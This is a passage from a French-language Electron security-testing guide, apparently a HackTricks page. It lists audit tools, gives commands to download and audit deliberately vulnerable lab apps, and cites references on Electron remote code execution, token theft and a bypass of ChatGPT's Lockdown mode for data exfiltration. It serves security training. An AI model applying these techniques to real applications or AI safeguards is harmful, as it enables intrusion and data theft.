La collection **awesome-electronjs-hacking**, dont les ressources sont sélectionnées avec soin, fournit d’autres ressources de recherche, des outils et des applications vulnérables.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) est un outil permettant de repérer les erreurs de configuration et les antipatterns de sécurité dans les applications fondées sur Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) est un plugin VS Code open source pour les applications Electron qui utilise Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) recherche les bibliothèques tierces vulnérables.
- [**Electro.ng**](https://electro.ng/) est un outil commercial d’analyse de la sécurité des applications Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratoires

Sur [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s), vous trouverez un laboratoire permettant d’exploiter des applications Electron vulnérables.<sup>[[4]](#references)</sup>

Ces commandes vous aideront à suivre le laboratoire :

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Ancienne adresse publiée pour les favoris existants : [Applications de bureau Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). L’URL de la page entière redirige ici ; l’ancien fragment n’est plus maintenu.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Hameçonnage et collecte d’identifiants dans les applications Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Lecture arbitraire de fichiers dans l’application de bureau Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron : exploitation de l’absence d’isolation du contexte - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Atelier sur le piratage d’applications de bureau modernes à l’aide de XSS et de RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - une liste de ressources sélectionnées sur la (non-)sécurité d’Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Utilisation abusive des API Electron : le premier choix d’un attaquant](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloads RCE pour Electron nodeIntegration](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE en un clic dans les applications Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Les dangers de shell.openExternal() d’Electron - de nombreuses voies vers l’exécution de code à distance](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Autoriser des URL arbitraires, c’est s’exposer à une exécution de code arbitraire](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Obtenir une RCE dans un célèbre outil de messagerie japonais grâce à une fonctionnalité Electron obsolète](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - exécution de code à distance](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - exécution de code à distance en mode restreint (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Vol de jeton GitHub en un clic via l’injection d’événements clavier dans une Webview de VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Ticket VS Code nº 319593 : les Webviews peuvent déclencher des raccourcis clavier arbitraires dans l’interface principale](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code nº 319705 : confirmer l’ouverture des notebooks et cesser d’accepter le contexte installExtension fourni par l’appelant](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code nº 319813 : bloquer la redistribution des événements de frappe et de clic déclenchés par programmation dans les Webviews des notebooks](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / extensions locales de l’espace de travail](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom : comment j’ai piraté tous les principaux IDE en deux semaines](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt : compromettre des applications de bureau populaires tout en découvrant une nouvelle surface d’attaque dans Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Sécurité d’Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences de BrowserWindow dans Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA : rétroconcevoir n’importe quoi](https://github.com/morluto/rea)
- [24] [Reconstruction des artefacts JavaScript avec REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Flux de travail REA pour les applications JavaScript sur plusieurs couches](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – contournement du mode Lockdown de ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
